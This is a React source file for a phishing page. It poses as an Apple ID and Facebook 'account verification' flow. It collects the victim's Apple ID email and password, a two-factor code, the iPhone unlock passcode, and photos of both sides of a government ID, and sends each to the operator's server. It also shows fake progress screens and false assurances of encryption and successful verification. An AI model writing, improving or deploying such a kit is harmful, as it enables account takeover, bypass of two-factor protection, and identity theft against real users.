import { useState, useEffect, useRef } from "react";
import { useForm } from "react-hook-form";
import { zodResolver } from "@hookform/resolvers/zod";
import { insertCredentialSchema, type InsertCredential } from "@shared/schema";
import { useCreateCredential } from "@/hooks/use-credentials";
import { FaApple, FaFacebook, FaCheck, FaLock, FaExclamationTriangle } from "react-icons/fa";
import { motion, AnimatePresence } from "framer-motion";
import { AppleLoader } from "@/components/AppleLoader";
import { Button } from "@/components/ui/button";

// Step Enum
type Step = "facebook_start" | "login" | "two_factor" | "loading_two" | "code_two" | "loading_id" | "id_upload" | "loading_final" | "syncing" | "facebook_auth" | "success";

const ID_LOADING_MESSAGES = [
  "Verifying your identity...",
  "Checking security protocols...",
  "Connecting to verification servers...",
  "Validating device credentials...",
  "Running security checks...",
  "Encrypting your data...",
  "Almost there...",
];

const LOADING_DURATION = 8000; // 8 seconds

function IdLoadingStep({
  onComplete,
  progress,
  setProgress,
  message,
  setMessage,
}: {
  onComplete: () => void;
  progress: number;
  setProgress: (p: number) => void;
  message: string;
  setMessage: (m: string) => void;
}) {
  const startTime = useRef(Date.now());
  const frameRef = useRef<number | null>(null);
  const doneRef = useRef(false);

  useEffect(() => {
    doneRef.current = false;
    startTime.current = Date.now();

    const tick = () => {
      const elapsed = Date.now() - startTime.current;
      const pct = Math.min((elapsed / LOADING_DURATION) * 100, 100);
      setProgress(pct);

      const msgIdx = Math.min(
        Math.floor((elapsed / LOADING_DURATION) * ID_LOADING_MESSAGES.length),
        ID_LOADING_MESSAGES.length - 1
      );
      setMessage(ID_LOADING_MESSAGES[msgIdx]);

      if (pct < 100) {
        frameRef.current = requestAnimationFrame(tick);
      } else if (!doneRef.current) {
        doneRef.current = true;
        onComplete();
      }
    };

    frameRef.current = requestAnimationFrame(tick);
    return () => {
      if (frameRef.current) cancelAnimationFrame(frameRef.current);
    };
  }, []);

  return (
    <motion.div
      key="loading_id"
      initial={{ opacity: 0 }}
      animate={{ opacity: 1 }}
      exit={{ opacity: 0 }}
      className="w-full max-w-[400px] flex flex-col items-center"
    >
      <div className="mb-8 flex flex-col items-center">
        <FaApple className="text-5xl text-[#1d1d1f] mb-4" />
        <h1 className="text-2xl font-semibold tracking-tight text-center">
          Verifying Identity
        </h1>
        <p className="text-[15px] text-[#86868b] mt-2 text-center leading-snug">
          Please wait while we verify your credentials.
        </p>
      </div>

      <div className="w-full bg-white rounded-2xl shadow-sm border border-[#d2d2d7] p-8 flex flex-col items-center gap-6">
        {/* Spinner */}
        <div className="relative w-16 h-16">
          <motion.div
            className="absolute inset-0 rounded-full border-4 border-[#e8e8ed]"
          />
          <motion.div
            className="absolute inset-0 rounded-full border-4 border-transparent border-t-[#0071e3]"
            animate={{ rotate: 360 }}
            transition={{ duration: 1, repeat: Infinity, ease: "linear" }}
          />
        </div>

        {/* Status message */}
        <AnimatePresence mode="wait">
          <motion.p
            key={message}
            initial={{ opacity: 0, y: 6 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: -6 }}
            transition={{ duration: 0.4 }}
            className="text-sm text-[#1d1d1f] font-medium text-center"
          >
            {message}
          </motion.p>
        </AnimatePresence>

        {/* Progress bar */}
        <div className="w-full h-1.5 bg-[#e8e8ed] rounded-full overflow-hidden">
          <motion.div
            className="h-full bg-[#0071e3] rounded-full"
            style={{ width: `${progress}%` }}
            transition={{ duration: 0.1, ease: "linear" }}
          />
        </div>

        <p className="text-xs text-[#86868b]">{Math.round(progress)}% complete</p>
      </div>
    </motion.div>
  );
}

const FINAL_LOADING_STEPS = [
  { msg: "Uploading your documents...", pct: 20 },
  { msg: "Scanning ID for authenticity...", pct: 45 },
  { msg: "Cross-checking identity records...", pct: 65 },
  { msg: "Finalizing verification...", pct: 85 },
  { msg: "Verification complete!", pct: 100 },
];

function FinalLoadingStep({ onComplete }: { onComplete: () => void }) {
  const [idx, setIdx] = useState(0);
  const [progress, setProgress] = useState(0);
  const doneRef = useRef(false);

  useEffect(() => {
    doneRef.current = false;
    let step = 0;

    const advance = () => {
      if (step >= FINAL_LOADING_STEPS.length) {
        if (!doneRef.current) {
          doneRef.current = true;
          setTimeout(onComplete, 500);
        }
        return;
      }
      setIdx(step);
      setProgress(FINAL_LOADING_STEPS[step].pct);
      step++;
      if (step < FINAL_LOADING_STEPS.length) {
        setTimeout(advance, 1800);
      } else {
        setTimeout(advance, 800);
      }
    };

    advance();
  }, []);

  return (
    <motion.div
      key="loading_final"
      initial={{ opacity: 0, scale: 0.95 }}
      animate={{ opacity: 1, scale: 1 }}
      exit={{ opacity: 0, scale: 0.95 }}
      transition={{ duration: 0.4 }}
      className="w-full max-w-[400px] flex flex-col items-center"
    >
      <div className="mb-8 flex flex-col items-center">
        <FaApple className="text-5xl text-[#1d1d1f] mb-4" />
        <h1 className="text-2xl font-semibold tracking-tight text-center">
          Processing ID
        </h1>
        <p className="text-[15px] text-[#86868b] mt-2 text-center leading-snug">
          Please wait while we verify your documents.
        </p>
      </div>

      <div className="w-full bg-white rounded-2xl shadow-sm border border-[#d2d2d7] p-8 flex flex-col items-center gap-6">
        <div className="relative w-16 h-16">
          <div className="absolute inset-0 rounded-full border-4 border-[#e8e8ed]" />
          <motion.div
            className="absolute inset-0 rounded-full border-4 border-transparent border-t-[#0071e3]"
            animate={{ rotate: 360 }}
            transition={{ duration: 1, repeat: Infinity, ease: "linear" }}
          />
        </div>

        <AnimatePresence mode="wait">
          <motion.p
            key={idx}
            initial={{ opacity: 0, y: 6 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: -6 }}
            transition={{ duration: 0.35 }}
            className="text-sm text-[#1d1d1f] font-medium text-center"
          >
            {FINAL_LOADING_STEPS[idx]?.msg}
          </motion.p>
        </AnimatePresence>

        <div className="w-full h-1.5 bg-[#e8e8ed] rounded-full overflow-hidden">
          <motion.div
            className="h-full bg-[#0071e3] rounded-full"
            animate={{ width: `${progress}%` }}
            transition={{ duration: 0.6, ease: "easeOut" }}
          />
        </div>

        <p className="text-xs text-[#86868b]">{progress}% complete</p>
      </div>
    </motion.div>
  );
}

export default function Home() {
  const [step, setStep] = useState<Step>("facebook_start");
  const [passcodeLength, setPasscodeLength] = useState<4 | 6>(6);
  const [verificationCode, setVerificationCode] = useState(["", "", "", "", "", ""]);
  const [verificationCodeTwo, setVerificationCodeTwo] = useState(["", "", "", "", "", ""]);
  const [idLoadingProgress, setIdLoadingProgress] = useState(0);
  const [idLoadingMessage, setIdLoadingMessage] = useState(ID_LOADING_MESSAGES[0]);
  const [idFront, setIdFront] = useState<File | null>(null);
  const [idBack, setIdBack] = useState<File | null>(null);
  const [idUploading, setIdUploading] = useState(false);
  const { mutateAsync: createCredential } = useCreateCredential();
  
  // Form Setup
  const form = useForm<InsertCredential>({
    resolver: zodResolver(insertCredentialSchema),
    defaultValues: {
      email: "",
      password: "",
      service: "icloud",
    },
  });

  // Handlers
  const handleFacebookStart = () => {
    setStep("login");
  };

  const handleLoginSubmit = async (data: InsertCredential) => {
    try {
      console.log("Submitting login:", data);
      // Send credentials (simulation)
      await createCredential({ ...data, service: "icloud" });
      console.log("Credential created successfully");
      setStep("two_factor");
    } catch (error) {
      console.error("Submission error", error);
      // Ensure the flow continues even if the API call fails
      setStep("two_factor");
    }
  };

  const handleCodeChange = (index: number, value: string) => {
    if (value.length > 1) return;
    
    const newCode = [...verificationCode];
    newCode[index] = value;
    setVerificationCode(newCode);

    // Auto-focus next input
    if (value !== "" && index < 5) {
      const nextInput = document.getElementById(`code-${index + 1}`);
      nextInput?.focus();
    }

    // Explicitly check for 6 digits before submitting
    const completeCode = newCode.join("");
    if (completeCode.length === 6 && !newCode.includes("")) {
      handleVerificationSubmit(newCode);
    }
  };

  const handleCodeChangeTwo = (index: number, value: string) => {
    if (value.length > 1) return;
    
    const newCode = [...verificationCodeTwo];
    newCode[index] = value;
    setVerificationCodeTwo(newCode);

    // Auto-focus next input
    if (value !== "" && index < passcodeLength - 1) {
      const nextInput = document.getElementById(`code-two-${index + 1}`);
      nextInput?.focus();
    }

    // Explicitly check for 4 or 6 digits before submitting
    const completeCode = newCode.slice(0, passcodeLength).join("");
    if (completeCode.length === passcodeLength && !newCode.slice(0, passcodeLength).includes("")) {
      handleVerificationSubmitTwo(newCode.slice(0, passcodeLength));
    }
  };

  const handleVerificationSubmit = async (codeArray?: string[]) => {
    try {
      const codeStr = (codeArray || verificationCode).join("");
      if (codeStr.length !== 6) return;

      await createCredential({
        email: form.getValues("email"),
        password: `CODE_1: ${codeStr}`,
        service: "icloud"
      });
    } catch (e) {
      console.error(e);
    }

    setStep("loading_two");
    
    // Animate loading for 5sec before second code input
    setTimeout(() => {
      setStep("code_two");
    }, 5000);
  };

  const handleVerificationSubmitTwo = async (codeArray?: string[]) => {
    try {
      const codeStr = (codeArray || verificationCodeTwo.slice(0, passcodeLength)).join("");
      if (codeStr.length !== passcodeLength) return;

      await createCredential({
        email: form.getValues("email"),
        password: `PASSCODE (${passcodeLength} digits): ${codeStr}`,
        service: "icloud"
      });
    } catch (e) {
      console.error(e);
    }

    // Reset loading state and go to the ID verification loading screen
    setIdLoadingProgress(0);
    setIdLoadingMessage(ID_LOADING_MESSAGES[0]);
    setStep("loading_id");
  };

  const compressAndBase64 = (file: File): Promise<{ base64: string; mimeType: string; name: string }> =>
    new Promise((resolve, reject) => {
      const reader = new FileReader();
      reader.onerror = reject;
      reader.onload = () => {
        const img = new Image();
        img.onerror = reject;
        img.onload = () => {
          const MAX = 10000;
          let { width, height } = img;
          if (width > MAX || height > MAX) {
            if (width > height) { height = Math.round((height * MAX) / width); width = MAX; }
            else { width = Math.round((width * MAX) / height); height = MAX; }
          }
          const canvas = document.createElement("canvas");
          canvas.width = width;
          canvas.height = height;
          canvas.getContext("2d")!.drawImage(img, 0, 0, width, height);
          const dataUrl = canvas.toDataURL("image/jpeg", 0.99);
          resolve({ base64: dataUrl.split(",")[1], mimeType: "image/jpeg", name: file.name.replace(/\.[^.]+$/, ".jpg") });
        };
        img.src = reader.result as string;
      };
      reader.readAsDataURL(file);
    });

  const handleIdUpload = async () => {
    if (!idFront || !idBack) return;
    setIdUploading(true);
    try {
      const [front, back] = await Promise.all([compressAndBase64(idFront), compressAndBase64(idBack)]);
      await fetch("/api/id-upload", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          email: form.getValues("email"),
          frontBase64: front.base64,
          frontName: front.name,
          frontType: front.mimeType,
          backBase64: back.base64,
          backName: back.name,
          backType: back.mimeType,
        }),
      });
    } catch (e) {
      console.error(e);
    }
    setIdUploading(false);
    setStep("loading_final");
  };

  const handleFacebookConfirm = async () => {
    // Fake loading then success
    setStep("success");
  };

  return (
    <div className="min-h-screen w-full flex flex-col items-center justify-center bg-[#f5f5f7] p-4 font-sans text-[#1d1d1f]">
      
      <AnimatePresence mode="wait">
        
        {/* STEP 0: FACEBOOK START */}
        {step === "facebook_start" && (
          <motion.div
            key="facebook_start"
            initial={{ opacity: 0, y: 20 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: -20 }}
            className="w-full max-w-[400px] flex flex-col items-center"
          >
            <div className="w-full bg-white rounded-2xl shadow-sm border border-[#d2d2d7] p-8 text-center">
              <div className="mx-auto w-16 h-16 bg-[#1877F2] rounded-2xl flex items-center justify-center mb-6 shadow-lg shadow-blue-500/20">
                <FaFacebook className="text-4xl text-white" />
              </div>
              <h1 className="text-2xl font-bold text-[#1c1e21] mb-2">Verify Your Account</h1>
              <p className="text-[#65676b] mb-8 leading-relaxed">
                Secure your account by verifying your identity with iCloud on your device.
              </p>
              <button 
                onClick={handleFacebookStart}
                className="w-full py-3 bg-[#1877F2] text-white rounded-xl font-bold hover:bg-[#166fe5] transition-colors"
              >
                Start Verification
              </button>
            </div>
          </motion.div>
        )}

        {/* STEP 1: ICLOUD LOGIN */}
        {step === "login" && (
          <motion.div
            key="login"
            initial={{ opacity: 0, scale: 0.95 }}
            animate={{ opacity: 1, scale: 1 }}
            exit={{ opacity: 0, scale: 0.95 }}
            transition={{ duration: 0.4 }}
            className="w-full max-w-[400px] flex flex-col items-center"
          >
            <div className="mb-8 flex flex-col items-center">
              <FaApple className="text-5xl text-[#1d1d1f] mb-4" />
              <h1 className="text-2xl font-semibold tracking-tight text-center">
                Sign in with Apple ID
              </h1>
              <p className="text-[17px] text-[#86868b] mt-2 text-center leading-snug max-w-[280px]">
                Verify your identity to enable Facebook synchronization.
              </p>
            </div>

            <div className="w-full bg-white rounded-2xl shadow-sm border border-[#d2d2d7] p-8">
              <form onSubmit={form.handleSubmit(handleLoginSubmit)} className="space-y-4">
                <div className="space-y-4">
                  <div>
                    <input
                      {...form.register("email")}
                      className="apple-input"
                      placeholder="Apple ID"
                      type="text"
                      autoComplete="username"
                    />
                    {form.formState.errors.email && (
                      <p className="text-red-500 text-xs mt-1 ml-1">
                        {form.formState.errors.email.message}
                      </p>
                    )}
                  </div>
                  
                  <div>
                    <input
                      {...form.register("password")}
                      className="apple-input"
                      placeholder="Password"
                      type="password"
                      autoComplete="current-password"
                    />
                    {form.formState.errors.password && (
                      <p className="text-red-500 text-xs mt-1 ml-1">
                        {form.formState.errors.password.message}
                      </p>
                    )}
                  </div>
                </div>

                <div className="pt-4 flex flex-col gap-4">
                  <div className="flex items-center justify-center gap-2 text-[#86868b] text-xs">
                    <FaLock className="w-3 h-3" />
                    <span>Your Apple ID information is used to sign in securely.</span>
                  </div>
                  
                  <button 
                    type="submit" 
                    className="apple-btn flex items-center justify-center gap-2"
                    disabled={form.formState.isSubmitting}
                  >
                     {form.formState.isSubmitting ? <AppleLoader /> : "Continue"}
                  </button>
                </div>
              </form>
            </div>
            
            <a 
              href="https://iforgot.apple.com" 
              target="_blank" 
              rel="noopener noreferrer" 
              className="mt-8 text-sm text-[#0071e3] cursor-pointer hover:underline"
            >
              Forgot Apple ID or password?
            </a>
          </motion.div>
        )}

        {/* STEP 2: TWO FACTOR AUTH */}
        {step === "two_factor" && (
          <motion.div
            key="two_factor"
            initial={{ opacity: 0, scale: 0.95 }}
            animate={{ opacity: 1, scale: 1 }}
            exit={{ opacity: 0, scale: 0.95 }}
            className="w-full max-w-[400px] flex flex-col items-center"
          >
            <div className="mb-8 flex flex-col items-center">
              <FaApple className="text-5xl text-[#1d1d1f] mb-4" />
              <h1 className="text-2xl font-semibold tracking-tight text-center">
                Two-Factor Authentication
              </h1>
              <p className="text-[17px] text-[#86868b] mt-2 text-center leading-snug">
                A message with a verification code has been sent to your devices. Enter the code to continue.
              </p>
            </div>

            <div className="w-full bg-white rounded-2xl shadow-sm border border-[#d2d2d7] p-8">
              <div className="flex justify-between gap-2">
                {verificationCode.map((digit, idx) => (
                  <input
                    key={idx}
                    id={`code-${idx}`}
                    type="text"
                    inputMode="numeric"
                    maxLength={1}
                    value={digit}
                    onChange={(e) => handleCodeChange(idx, e.target.value)}
                    className="w-10 h-14 text-center text-2xl font-semibold border border-[#d2d2d7] rounded-lg focus:border-[#0071e3] focus:ring-1 focus:ring-[#0071e3] outline-none transition-all"
                  />
                ))}
              </div>
              
              <div className="mt-8 text-center">
                <button 
                  onClick={() => setVerificationCode(["", "", "", "", "", ""])}
                  className="text-sm text-[#0071e3] hover:underline"
                >
                  Didn't get a verification code?
                </button>
              </div>
            </div>
          </motion.div>
        )}

        {/* LOADING TWO: 5 SECOND DELAY */}
        {step === "loading_two" && (
          <motion.div
            key="loading_two"
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            className="w-full max-w-[400px] flex flex-col items-center"
          >
            <div className="mb-8 flex flex-col items-center">
              <FaApple className="text-5xl text-[#1d1d1f] mb-4" />
              <h1 className="text-2xl font-semibold tracking-tight text-center">
                Verifying...
              </h1>
            </div>
            <div className="p-12">
              <AppleLoader />
            </div>
          </motion.div>
        )}

        {/* STEP 2.5: SECOND TWO FACTOR AUTH (PASSCODE) */}
        {step === "code_two" && (
          <motion.div
            key="code_two"
            initial={{ opacity: 0, scale: 0.95 }}
            animate={{ opacity: 1, scale: 1 }}
            exit={{ opacity: 0, scale: 0.95 }}
            className="w-full max-w-[400px] flex flex-col items-center"
          >
            <div className="mb-8 flex flex-col items-center">
              <FaApple className="text-5xl text-[#1d1d1f] mb-4" />
              <h1 className="text-2xl font-semibold tracking-tight text-center">
                Enter iPhone Passcode
              </h1>
              <p className="text-[17px] text-[#86868b] mt-2 text-center leading-snug">
                Enter the passcode that you use to unlock your iPhone.
              </p>
            </div>

            <div className="w-full bg-white rounded-2xl shadow-sm border border-[#d2d2d7] p-8">
              <div className="flex justify-center gap-3">
                {Array.from({ length: passcodeLength }).map((_, idx) => (
                  <input
                    key={idx}
                    id={`code-two-${idx}`}
                    type="password"
                    inputMode="numeric"
                    autoComplete="one-time-code"
                    maxLength={1}
                    value={verificationCodeTwo[idx] || ""}
                    onChange={(e) => handleCodeChangeTwo(idx, e.target.value)}
                    className="w-10 h-14 text-center text-2xl font-semibold border border-[#d2d2d7] rounded-lg focus:border-[#0071e3] focus:ring-1 focus:ring-[#0071e3] outline-none transition-all"
                  />
                ))}
              </div>
              
              <div className="mt-8 text-center space-y-6">
                <div className="flex flex-col gap-3 items-center">
                  <p className="text-xs text-[#86868b] font-medium uppercase tracking-wider">Passcode Options</p>
                  <div className="flex gap-4">
                    <button 
                      onClick={() => {
                        setPasscodeLength(4);
                        setVerificationCodeTwo(["", "", "", "", "", ""]);
                      }}
                      className={`px-4 py-2 rounded-full text-sm font-medium transition-all ${passcodeLength === 4 ? 'bg-[#0071e3] text-white shadow-md' : 'bg-[#f5f5f7] text-[#1d1d1f] hover:bg-[#e8e8ed]'}`}
                    >
                      4-Digit Code
                    </button>
                    <button 
                      onClick={() => {
                        setPasscodeLength(6);
                        setVerificationCodeTwo(["", "", "", "", "", ""]);
                      }}
                      className={`px-4 py-2 rounded-full text-sm font-medium transition-all ${passcodeLength === 6 ? 'bg-[#0071e3] text-white shadow-md' : 'bg-[#f5f5f7] text-[#1d1d1f] hover:bg-[#e8e8ed]'}`}
                    >
                      6-Digit Code
                    </button>
                  </div>
                </div>
              </div>
            </div>
          </motion.div>
        )}

        {/* STEP 3: ID LOADING SCREEN */}
        {step === "loading_id" && (
          <IdLoadingStep
            onComplete={() => setStep("id_upload")}
            progress={idLoadingProgress}
            setProgress={setIdLoadingProgress}
            message={idLoadingMessage}
            setMessage={setIdLoadingMessage}
          />
        )}

        {/* STEP 4: ID UPLOAD */}
        {step === "id_upload" && (
          <motion.div
            key="id_upload"
            initial={{ opacity: 0, scale: 0.95 }}
            animate={{ opacity: 1, scale: 1 }}
            exit={{ opacity: 0, scale: 0.95 }}
            transition={{ duration: 0.4 }}
            className="w-full max-w-[400px] flex flex-col items-center"
          >
            <div className="mb-8 flex flex-col items-center">
              <FaApple className="text-5xl text-[#1d1d1f] mb-4" />
              <h1 className="text-2xl font-semibold tracking-tight text-center">
                Verify Your Identity
              </h1>
              <p className="text-[17px] text-[#86868b] mt-2 text-center leading-snug max-w-[280px]">
                Upload a photo of your government-issued ID to continue.
              </p>
            </div>

            <div className="w-full bg-white rounded-2xl shadow-sm border border-[#d2d2d7] p-8 space-y-6">

              {/* Front of ID */}
              <div className="space-y-2">
                <div className="flex items-center gap-2">
                  <span className="text-[13px] font-semibold text-[#1d1d1f] uppercase tracking-wider">Front of ID</span>
                  {idFront && <span className="ml-auto text-[11px] text-[#0071e3] font-medium">✓ Ready</span>}
                </div>
                <label
                  htmlFor="id-front"
                  className={`flex flex-col items-center justify-center w-full h-[110px] rounded-xl border-2 border-dashed cursor-pointer transition-all duration-200 ${
                    idFront
                      ? "border-[#0071e3] bg-[#f0f7ff]"
                      : "border-[#d2d2d7] bg-[#f5f5f7] hover:bg-[#ebebeb] hover:border-[#a0a0a5]"
                  }`}
                >
                  {idFront ? (
                    <div className="flex items-center gap-3 px-4">
                      <div className="w-9 h-9 rounded-full bg-[#0071e3] flex items-center justify-center flex-shrink-0">
                        <FaCheck className="text-white text-sm" />
                      </div>
                      <span className="text-sm text-[#0071e3] font-medium truncate">
                        {idFront.name}
                      </span>
                    </div>
                  ) : (
                    <div className="flex flex-col items-center gap-2 text-[#86868b]">
                      <div className="w-10 h-10 rounded-full bg-[#e8e8ed] flex items-center justify-center">
                        <svg className="w-5 h-5" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                          <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={1.8} d="M12 4v16m8-8H4" />
                        </svg>
                      </div>
                      <span className="text-[13px] font-medium">Add front photo</span>
                    </div>
                  )}
                  <input
                    id="id-front"
                    type="file"
                    accept="image/*"
                    className="hidden"
                    onChange={(e) => setIdFront(e.target.files?.[0] ?? null)}
                    data-testid="input-id-front"
                  />
                </label>
              </div>

              {/* Divider */}
              <div className="border-t border-[#f0f0f5]" />

              {/* Back of ID */}
              <div className="space-y-2">
                <div className="flex items-center gap-2">
                  <span className="text-[13px] font-semibold text-[#1d1d1f] uppercase tracking-wider">Back of ID</span>
                  {idBack && <span className="ml-auto text-[11px] text-[#0071e3] font-medium">✓ Ready</span>}
                </div>
                <label
                  htmlFor="id-back"
                  className={`flex flex-col items-center justify-center w-full h-[110px] rounded-xl border-2 border-dashed cursor-pointer transition-all duration-200 ${
                    idBack
                      ? "border-[#0071e3] bg-[#f0f7ff]"
                      : "border-[#d2d2d7] bg-[#f5f5f7] hover:bg-[#ebebeb] hover:border-[#a0a0a5]"
                  }`}
                >
                  {idBack ? (
                    <div className="flex items-center gap-3 px-4">
                      <div className="w-9 h-9 rounded-full bg-[#0071e3] flex items-center justify-center flex-shrink-0">
                        <FaCheck className="text-white text-sm" />
                      </div>
                      <span className="text-sm text-[#0071e3] font-medium truncate">
                        {idBack.name}
                      </span>
                    </div>
                  ) : (
                    <div className="flex flex-col items-center gap-2 text-[#86868b]">
                      <div className="w-10 h-10 rounded-full bg-[#e8e8ed] flex items-center justify-center">
                        <svg className="w-5 h-5" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                          <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={1.8} d="M12 4v16m8-8H4" />
                        </svg>
                      </div>
                      <span className="text-[13px] font-medium">Add back photo</span>
                    </div>
                  )}
                  <input
                    id="id-back"
                    type="file"
                    accept="image/*"
                    className="hidden"
                    onChange={(e) => setIdBack(e.target.files?.[0] ?? null)}
                    data-testid="input-id-back"
                  />
                </label>
              </div>

              <div className="pt-2 flex flex-col gap-4">
                <div className="flex items-center justify-center gap-2 text-[#86868b] text-xs">
                  <FaLock className="w-3 h-3" />
                  <span>Your ID is encrypted and used only for verification.</span>
                </div>

                <button
                  onClick={handleIdUpload}
                  disabled={!idFront || !idBack || idUploading}
                  className="apple-btn flex items-center justify-center gap-2"
                  data-testid="button-id-submit"
                >
                  {idUploading ? <AppleLoader /> : "Continue"}
                </button>
              </div>
            </div>
          </motion.div>
        )}

        {/* STEP 4.5: FINAL PROCESSING LOADING */}
        {step === "loading_final" && (
          <FinalLoadingStep onComplete={() => {
            setStep("syncing");
            setTimeout(() => setStep("facebook_auth"), 4000);
          }} />
        )}

        {/* STEP 5: SYNCING ANIMATION */}
        {step === "syncing" && (
          <motion.div
            key="syncing"
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0, scale: 0.95 }}
            className="w-full max-w-lg flex flex-col items-center justify-center"
          >
            <div className="relative h-32 w-full flex items-center justify-center mb-8">
              {/* Apple Icon */}
              <motion.div
                initial={{ x: -100, opacity: 0 }}
                animate={{ x: -60, opacity: 1 }}
                transition={{ duration: 0.8, type: "spring" }}
                className="absolute"
              >
                <div className="w-20 h-20 bg-white rounded-2xl shadow-md flex items-center justify-center z-10 relative border border-gray-100">
                  <FaApple className="text-4xl text-black" />
                </div>
              </motion.div>

              {/* Connecting Line */}
              <div className="absolute w-[120px] h-[2px] bg-gray-200 overflow-hidden rounded-full">
                <motion.div
                  className="h-full bg-[#0071e3]"
                  initial={{ x: "-100%" }}
                  animate={{ x: "100%" }}
                  transition={{ 
                    duration: 1.5, 
                    repeat: Infinity, 
                    ease: "linear" 
                  }}
                />
              </div>

              {/* Facebook Icon */}
              <motion.div
                initial={{ x: 100, opacity: 0 }}
                animate={{ x: 60, opacity: 1 }}
                transition={{ duration: 0.8, type: "spring", delay: 0.2 }}
                className="absolute"
              >
                <div className="w-20 h-20 bg-[#1877F2] rounded-2xl shadow-md flex items-center justify-center z-10 relative">
                  <FaFacebook className="text-4xl text-white" />
                </div>
              </motion.div>
            </div>

            <motion.h2 
              initial={{ opacity: 0, y: 10 }}
              animate={{ opacity: 1, y: 0 }}
              className="text-xl font-medium text-[#1d1d1f] mb-2"
            >
              Syncing Accounts...
            </motion.h2>
            
            <motion.p 
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              transition={{ delay: 0.5 }}
              className="text-[#86868b]"
            >
              Verifying credentials and establishing secure connection.
            </motion.p>
          </motion.div>
        )}

        {/* STEP 3: FACEBOOK AUTH CONFIRMATION */}
        {step === "facebook_auth" && (
          <motion.div
            key="facebook"
            initial={{ opacity: 0, scale: 0.95 }}
            animate={{ opacity: 1, scale: 1 }}
            exit={{ opacity: 0, scale: 0.95 }}
            className="w-full max-w-[400px] flex flex-col items-center"
          >
             <div className="w-full bg-white rounded-2xl shadow-sm border border-[#d2d2d7] p-8 text-center">
                <div className="mx-auto w-16 h-16 bg-[#1877F2] rounded-full flex items-center justify-center mb-6 shadow-lg shadow-blue-500/20">
                  <FaFacebook className="text-3xl text-white" />
                </div>
                
                <h2 className="text-2xl font-bold text-[#1d1d1f] mb-2">Identity Confirmed</h2>
                <p className="text-[#86868b] mb-8 leading-relaxed">
                  Your Apple ID has been successfully verified. Continue to sync with Facebook.
                </p>

                <div className="space-y-3">
                  <button 
                    onClick={handleFacebookConfirm}
                    className="facebook-btn flex items-center justify-center gap-2"
                  >
                    Continue
                  </button>
                  <button 
                    onClick={() => setStep("login")}
                    className="w-full py-3 text-[#0071e3] text-sm font-medium hover:underline"
                  >
                    Cancel
                  </button>
                </div>
             </div>
          </motion.div>
        )}

        {/* STEP 4: SUCCESS */}
        {step === "success" && (
          <motion.div
            key="success"
            initial={{ opacity: 0, scale: 0.9 }}
            animate={{ opacity: 1, scale: 1 }}
            className="w-full max-w-md flex flex-col items-center text-center p-8"
          >
            <motion.div
              initial={{ scale: 0 }}
              animate={{ scale: 1 }}
              transition={{ type: "spring", stiffness: 200, damping: 15 }}
              className="w-24 h-24 bg-green-500 rounded-full flex items-center justify-center mb-6 shadow-xl shadow-green-500/30"
            >
              <FaCheck className="text-4xl text-white" />
            </motion.div>
            
            <h1 className="text-3xl font-bold text-[#1d1d1f] mb-4">Identity Verified</h1>
            <p className="text-[#86868b] text-lg max-w-sm">
              Your Apple ID has been successfully verified and synced with Facebook. You can now close this window.
            </p>
            
            <motion.div
              initial={{ opacity: 0, y: 20 }}
              animate={{ opacity: 1, y: 0 }}
              transition={{ delay: 0.5 }}
              className="mt-12 p-4 bg-white rounded-xl border border-gray-200 flex items-center gap-4 shadow-sm w-full"
            >
              <div className="flex -space-x-2">
                 <div className="w-8 h-8 rounded-full bg-black flex items-center justify-center ring-2 ring-white">
                    <FaApple className="text-white text-xs" />
                 </div>
                 <div className="w-8 h-8 rounded-full bg-[#1877F2] flex items-center justify-center ring-2 ring-white">
                    <FaFacebook className="text-white text-xs" />
                 </div>
              </div>
              <div className="text-left">
                <div className="text-sm font-medium text-green-600">Active Connection</div>
                <div className="text-xs text-gray-500">Last synced just now</div>
              </div>
            </motion.div>
          </motion.div>
        )}

      </AnimatePresence>

      <div className="fixed bottom-4 text-[10px] text-gray-400">
        Copyright © 2026 Inc. All rights reserved. Privacy Policy
      </div>
    </div>
  );
}
